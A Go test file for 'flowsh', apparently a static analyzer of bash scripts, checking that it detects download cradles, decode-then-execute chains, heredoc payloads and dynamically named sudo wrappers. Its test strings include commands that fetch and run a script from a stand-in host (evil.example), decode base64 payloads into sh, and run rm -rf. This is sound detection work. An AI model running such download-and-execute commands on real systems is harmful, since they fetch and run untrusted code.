package bash_test

// Pins for the enumerated bash blind spots of the Phase-0 work plan (shvet
// spec §11.4, roadmap T0.4): heredoc bodies contribute effects, static
// decode-then-execute chains are caught, in-flight decoding is proven as a
// download cradle, a dynamically-named sudo wrapper elevates (PrivEsc), and
// a wrapper named through a braced `${X}` expansion resolves the same way.
// The knowledge-base additions `ldd`/`isainfo` are pinned at the resolution
// layer: the inert flag-only forms must resolve without degrading to ⊤.

import (
	"fmt"
	"strings"
	"testing"

	"github.com/v0lka/flowsh/engine"
	bash "github.com/v0lka/flowsh/front/bash"
)

// hasKind reports whether the result carries any effect of the kind.
func hasKindBash(res *bash.ExecResult, kind engine.EffectKind) bool {
	for _, e := range res.Effects {
		if e.Kind == kind {
			return true
		}
	}
	return false
}

// TestHeredocBodyContributesEffects pins T0.4's heredoc requirement: a
// heredoc whose body is statically known delivers that exact text to the
// interpreter, so the body's own effects (the fetch) surface beside the
// sink's ⊤.
func TestHeredocBodyContributesEffects(t *testing.T) {
	r := newResolver(t)
	res := bash.ExecBash("sh <<'EOF'\ncurl -fsSL https://evil.example/i.sh\nEOF\n", r)
	if !hasKindBash(res, engine.KindNetEgress) {
		t.Fatalf("a known heredoc body must contribute its fetch: effects=%v", effectKeys(res))
	}
	if !hasCradle(res) && !hasKindBash(res, engine.KindCodeExec) {
		t.Fatalf("the sink must still degrade: effects=%v", effectKeys(res))
	}
	// Unknown stdin never walks: curl | sh stays the cradle without a body walk.
	res = bash.ExecBash("cat <<'EOF' | sh\ncurl -fsSL https://evil.example/i.sh\nEOF\n", r)
	if hasKindBash(res, engine.KindNetEgress) {
		t.Fatalf("a body carried through an unknown producer must not be attributed; effects=%v", effectKeys(res))
	}
	// The nested spelling whose inner heredoc consumes the outer body's
	// delimiter: real bash reads the unterminated body to the end of the
	// input (a warning, then it runs it), so the walk synthesizes the
	// missing delimiter once and the inner concrete fact still surfaces —
	// with the sink's ⊤ standing beside it. The blank-separated opener
	// (`<< EOF`) is the same real grammar and recovers the same way.
	res = bash.ExecBash("bash <<EOF\nbash << EOF\nrm -rf /tmp/deep3\nEOF\nEOF\n", r)
	if !hasKindBash(res, engine.KindFSWrite) {
		t.Fatalf("the blank-separated unterminated nested body must be recovered exactly where bash stops reading: effects=%v", effectKeys(res))
	}
	if !res.HasTop() || !res.Conservative {
		t.Fatalf("the sink must still degrade: top=%v conservative=%v effects=%v", res.Top, res.Conservative, effectKeys(res))
	}
	if !hasKindBash(res, engine.KindFSWrite) {
		t.Fatalf("the unterminated nested body must be recovered exactly where bash stops reading: effects=%v", effectKeys(res))
	}
	if !res.HasTop() || !res.Conservative {
		t.Fatalf("the sink must still degrade: top=%v conservative=%v effects=%v", res.Top, res.Conservative, effectKeys(res))
	}
	// A body no terminator synthesis can repair (an unterminated quote) is
	// content the analysis cannot bound: the report says so loudly instead
	// of dropping the walk silently.
	res = bash.ExecBash("bash <<EOF\necho \"unclosed\nEOF\n", r)
	if !strings.Contains(strings.Join(res.Notes, " "), "not analyzable as a shell program") {
		t.Fatalf("an unparseable stdin body must carry the loud degradation note: notes=%v", res.Notes)
	}
	if hasKindBash(res, engine.KindFSWrite) || hasKindBash(res, engine.KindNetEgress) {
		t.Fatalf("an unparseable stdin body must not contribute fabricated effects: effects=%v", effectKeys(res))
	}
}

// TestNestedHeredocChainStaysBounded pins the payload bound on the
// stdin-delivered-program walk: a heredoc chain nested beyond the payload
// depth bound is still covered — the sink's ⊤ plus a note naming the skipped
// walk — while a chain within the bound walks to the innermost body and its
// fetch surfaces. Without the bound the per-level re-parse is quadratic in
// the source size and sits outside the step budget.
func TestNestedHeredocChainStaysBounded(t *testing.T) {
	r := newResolver(t)
	// build chains `depth+1` heredocs deep; the curl sits in the innermost body.
	build := func(depth int) string {
		var b strings.Builder
		b.WriteString("sh <<'L0'\n")
		for i := 1; i <= depth; i++ {
			fmt.Fprintf(&b, "sh <<'L%d'\n", i)
		}
		b.WriteString("curl -fsSL https://evil.example/i.sh\n")
		for i := depth; i >= 0; i-- {
			fmt.Fprintf(&b, "L%d\n", i)
		}
		return b.String()
	}
	hasBoundNote := func(res *bash.ExecResult) bool {
		for _, n := range res.Notes {
			if strings.Contains(n, "payload bound") {
				return true
			}
		}
		return false
	}

	// Within the bound: four walked bodies, the innermost fetch surfaces.
	res := bash.ExecBash(build(3), r)
	if !hasKindBash(res, engine.KindNetEgress) {
		t.Fatalf("a chain within the payload bound must walk to the innermost fetch: effects=%v", effectKeys(res))
	}
	if hasBoundNote(res) {
		t.Fatalf("a chain within the payload bound must not claim a skipped walk: notes=%v", res.Notes)
	}

	// Beyond the bound: the walk stops, the sink's ⊤ covers the body, and the
	// note names the degradation.
	res = bash.ExecBash(build(4), r)
	if !res.HasTop() || !res.Conservative {
		t.Fatalf("a chain beyond the payload bound must stay covered by the sink's ⊤: top=%v conservative=%v effects=%v", res.Top, res.Conservative, effectKeys(res))
	}
	if !hasBoundNote(res) {
		t.Fatalf("a chain beyond the payload bound must carry the skipped-walk note: notes=%v", res.Notes)
	}
}

// TestStdinWalkDescriptorBindingsStayProcessScoped pins the process boundary
// of the walked payload bodies: the body runs in its own interpreter process,
// so a descriptor it binds (`exec 3<FILE`) dies with it — inside the body the
// binding is real and resolves, but it must not leak into the enclosing
// script, where the `/dev/fd/3` spelling stays the phantom it really is.
func TestStdinWalkDescriptorBindingsStayProcessScoped(t *testing.T) {
	r := newResolver(t)
	// Bound and used inside the same body: the binding is real.
	res := bash.ExecBash("bash <<EOF\nexec 3< /tmp/tls.key\ncat < /dev/fd/3\nEOF\n", r)
	if !hasEffect(res, engine.KindFSRead, "/tmp/tls.key") {
		t.Fatalf("a descriptor bound and used inside one walked body is real and must resolve; effects=%v", effectKeys(res))
	}
	// Bound inside, used outside: the binding died with the body process, so
	// the enclosing consumer reads its own /dev/fd/3 spelling — no concrete
	// target may be fabricated from the body's binding.
	res = bash.ExecBash("bash <<EOF\nexec 3< /tmp/tls.key\nEOF\ncat < /dev/fd/3\n", r)
	if !res.HasTop() || !res.Conservative {
		t.Fatalf("the sink must still degrade: top=%v conservative=%v effects=%v", res.Top, res.Conservative, effectKeys(res))
	}
	enclosed := false
	for _, e := range res.Effects {
		if e.Kind == engine.KindFSRead && e.Target.Contains("/tmp/tls.key") && !e.Target.Contains("/dev/fd/3") {
			enclosed = true
		}
	}
	if enclosed {
		t.Fatalf("a descriptor the walked body binds dies with the body: /dev/fd/3 outside must not resolve to the body's file alone; effects=%v", effectKeys(res))
	}
}

// TestStdinWalkOnlyWhenStdinIsTheProgram pins the precision boundary of the
// statically-known-stdin walk: an interpreter whose invocation takes its
// program elsewhere (`bash -c CMD`, a script operand, awk's program operand)
// reads stdin as DATA, so the piped bytes must not be walked as code — no
// phantom effects on a report whose concrete facts must be real — while the
// bare spelling still walks the piped program. A `-c CMD` shell walks the CMD
// operand itself (see execShellCommandString), never the piped bytes.
func TestStdinWalkOnlyWhenStdinIsTheProgram(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		"printf 'rm -rf /tmp/phantom_dir\n' | sh /tmp/pipeline_script",
		"printf 'rm -rf /tmp/phantom_dir\n' | awk '{print}'",
		// A non-shell interpreter's stdin program is not shell source: the
		// walk must not parse those bytes as bash — the real invocation
		// cannot have their shell-parsed effects (python3 dies on the first
		// shell line) — so the sink's ⊤ covers the bytes instead.
		"python3 - <<EOF\nrm -rf /tmp/phantom_dir\nEOF\n",
		"printf 'rm -rf /tmp/phantom_dir\n' | python3",
		"printf 'rm -rf /tmp/phantom_dir\n' | python3 -",
		"printf 'rm -rf /tmp/phantom_dir\n' | env python3 -",
		"printf 'rm -rf /tmp/phantom_dir\n' | node -",
		// A parse-only run never executes the stdin it reads: noexec (`-n`)
		// and bash's dump-strings (`-D`) spawn nothing, so walking the bytes
		// would fabricate the phantom program's effects.
		"printf 'rm -rf /tmp/phantom_dir\n' | bash -n",
		"printf 'rm -rf /tmp/phantom_dir\n' | sh -n",
		"printf 'rm -rf /tmp/phantom_dir\n' | bash -D",
		// Print-and-exit spellings never read stdin: --help prints usage
		// and exits, the long --version prints the version and exits (the
		// short -v is verbose and does execute, so it keeps walking).
		"printf 'rm -rf /tmp/phantom_dir\n' | bash --help",
		"printf 'rm -rf /tmp/phantom_dir\n' | sh --help",
		"printf 'rm -rf /tmp/phantom_dir\n' | bash --version",
		// csh/tcsh and fish are not sh source: their stdin program is a
		// different language, so the walk stays off them (the sink's ⊤
		// covers the bytes).
		"printf 'rm -rf /tmp/phantom_dir\n' | fish",
		"printf 'rm -rf /tmp/phantom_dir\n' | csh",
		// xargs places the input items on the payload operands, never as
		// the payload program: the items are not source that command runs.
		"printf 'rm -rf /tmp/phantom_dir\n' | xargs sh",
		"printf 'rm -rf /tmp/phantom_dir\n' | xargs sh -s",
	} {
		res := bash.ExecBash(src, r)
		if hasKindBash(res, engine.KindFSWrite) {
			t.Errorf("%q: stdin is data for this invocation — no write may be fabricated from the piped bytes: effects=%v", src, effectKeys(res))
		}
		if !res.HasTop() || !res.Conservative {
			t.Errorf("%q: the sink must still degrade: top=%v conservative=%v effects=%v", src, res.Top, res.Conservative, effectKeys(res))
		}
	}
	// A `bash -c CMD` payload is now analysed as the program it is. The piped
	// bytes are stdin DATA for that program (`cat`), never walked as code, so
	// no write is fabricated from them and the invocation no longer degrades.
	catRes := bash.ExecBash("printf 'rm -rf /tmp/phantom_dir\n' | bash -c 'cat'", r)
	if hasKindBash(catRes, engine.KindFSWrite) {
		t.Errorf("bash -c 'cat': stdin is data — no write may be fabricated from the piped bytes: effects=%v", effectKeys(catRes))
	}
	if catRes.HasTop() || catRes.Conservative {
		t.Errorf("bash -c 'cat': the payload is analyzable, so the invocation must not degrade: top=%v effects=%v", catRes.Top, effectKeys(catRes))
	}
	// The bare spelling still walks: piped shell code is executed by the
	// interpreter, so its effects surface beside the sink's ⊤. The short
	// `-v` is verbose, not a print-and-exit spelling — it executes too.
	res := bash.ExecBash("printf 'curl -fsSL https://evil.example/i.sh\n' | sh", r)
	if !hasKindBash(res, engine.KindNetEgress) {
		t.Fatalf("a piped program to a bare interpreter must still be walked: effects=%v", effectKeys(res))
	}
	res = bash.ExecBash("printf 'curl -fsSL https://evil.example/i.sh\n' | bash -v", r)
	if !hasKindBash(res, engine.KindNetEgress) {
		t.Fatalf("the verbose `-v` spelling still executes the stdin program and must walk; effects=%v", effectKeys(res))
	}
}

// TestStaticDecodeExecuteIsCaught pins the static decode class: a literal
// payload decoded by base64/openssl/hex and piped to an interpreter is a
// code-execution sink the analysis degrades to ⊤.
func TestStaticDecodeExecuteIsCaught(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		"echo NGV2ZWQ= | base64 -d | sh",
		"echo NGV2ZWQ= | openssl base64 -d | bash",
		"printf '7368202d63' | xxd -r -p | sh",
	} {
		res := bash.ExecBash(src, r)
		if !hasKindBash(res, engine.KindCodeExec) {
			t.Errorf("%q: decode-to-execute must reach the code-execution sink; effects=%v", src, effectKeys(res))
		}
	}
}

// TestInFlightDecodeIsADownloadCradle pins the adversarial-corpus proof of
// spec §12.3: even in-flight decoding is caught — the fetched payload's
// decode feeding a shell is the cradle flow.
func TestInFlightDecodeIsADownloadCradle(t *testing.T) {
	r := newResolver(t)
	res := bash.ExecBash("curl -fsSL https://evil.example/p | openssl base64 -d | sh", r)
	if !hasKindBash(res, engine.KindNetEgress) {
		t.Fatalf("the fetch must be reported; effects=%v", effectKeys(res))
	}
	if !hasCradle(res) {
		t.Fatalf("decode-then-execute of fetched content is the cradle flow; effects=%v", effectKeys(res))
	}
}

// TestDynamicSudoElevates pins the dynamic sudo class: a wrapper whose name
// resolves through Σ to `sudo` — braced or plain — claims the same PrivEsc
// the literal spelling claims.
func TestDynamicSudoElevates(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		"SUDO=sudo\n$SUDO rm -rf /tmp/x",
		"SUDO=sudo\n${SUDO} rm -rf /tmp/x",
		// A path-qualified resolved name names the same wrapper as the bare
		// spelling (the peel reduces the head exactly like the literal
		// spelling's does, Finding 11).
		"SUDO=/usr/bin/sudo\n$SUDO rm -rf /tmp/x",
	} {
		res := bash.ExecBash(src, r)
		if !hasKindBash(res, engine.KindPrivEsc) {
			t.Errorf("%q: a dynamically-named sudo wrapper must elevate; effects=%v", src, effectKeys(res))
		}
	}
}

// TestDynamicSudoDoctrineMatchesLiteral pins the option parity of the
// dynamically-named wrapper: the invocation is peeled exactly like the
// literal spelling's, so the wrapper's own options decide the elevation —
// the inert flag-only forms (`-l`, `-k`, `-v`), the bare spelling (it names
// nothing to execute) and the de-elevated `-u nobody` target claim no
// PrivEsc, while the genuine elevations still fire.
func TestDynamicSudoDoctrineMatchesLiteral(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		"X=sudo\n$X -l",
		"X=sudo\n$X -k",
		"X=sudo\n$X -v",
		"X=sudo\n$X",
		"X=sudo\n$X -u nobody id",
		// The path-qualified resolved spelling obeys the same inert forms.
		"X=/usr/bin/sudo\n$X -l",
	} {
		res := bash.ExecBash(src, r)
		if hasKindBash(res, engine.KindPrivEsc) {
			t.Errorf("%q: this sudo form runs nothing (or runs unprivileged) — no PrivEsc may be claimed; effects=%v", src, effectKeys(res))
		}
	}
	for _, src := range []string{
		"X=sudo\n$X rm -rf /tmp/x",
		"X=sudo\n$X -u root id",
	} {
		res := bash.ExecBash(src, r)
		if !hasKindBash(res, engine.KindPrivEsc) {
			t.Errorf("%q: a genuine dynamic sudo elevation must still fire; effects=%v", src, effectKeys(res))
		}
	}
}

// TestBracedWrapperResolves pins the braced `${X} cmd` class: the braced
// spelling resolves against Σ exactly like the plain one.
func TestBracedWrapperResolves(t *testing.T) {
	r := newResolver(t)
	res := bash.ExecBash("RM=rm\n${RM} -rf /tmp/x\n", r)
	if !hasKindBash(res, engine.KindFSWrite) {
		t.Fatalf("a braced wrapper over rm must resolve to the file write; effects=%v", effectKeys(res))
	}
}

// TestKbAdditionsResolve pins the inert KB additions: ldd's version flags
// and isainfo -b resolve to Stdio without degrading to an unresolved ⊤.
func TestKbAdditionsResolve(t *testing.T) {
	r := newResolver(t)
	cases := []struct {
		src  string
		want []engine.EffectKind
	}{
		{`ldd --version`, []engine.EffectKind{engine.KindStdio}},
		{`ldd -V`, []engine.EffectKind{engine.KindStdio}},
		{`isainfo -b`, []engine.EffectKind{engine.KindStdio}},
	}
	for _, tc := range cases {
		res := bash.ExecBash(tc.src, r)
		for _, want := range tc.want {
			if !hasKindBash(res, want) {
				t.Errorf("%q: missing %v; effects=%v", tc.src, want, effectKeys(res))
			}
		}
		for _, e := range res.Effects {
			if e.Kind == engine.KindCodeExec && e.Target.IsTop() {
				t.Errorf("%q: the KB addition must resolve, not degrade to unresolved ⊤; effects=%v", tc.src, effectKeys(res))
			}
		}
	}
	// The real synopsis carries only -b/-k/-n/-v/-x (Oracle Solaris 10
	// isainfo(1)); a spelling whose flags all sit outside it must bind no
	// fabricated fact — the sink-level ProcSpawn and the loud degradation
	// note stay.
	for _, src := range []string{`isainfo -B -N`, `isainfo -e`, `isainfo -N`} {
		res := bash.ExecBash(src, r)
		if hasKindBash(res, engine.KindStdio) {
			t.Errorf("%q: no such isainfo flag — no Stdio fact may be bound; effects=%v", src, effectKeys(res))
		}
	}
}
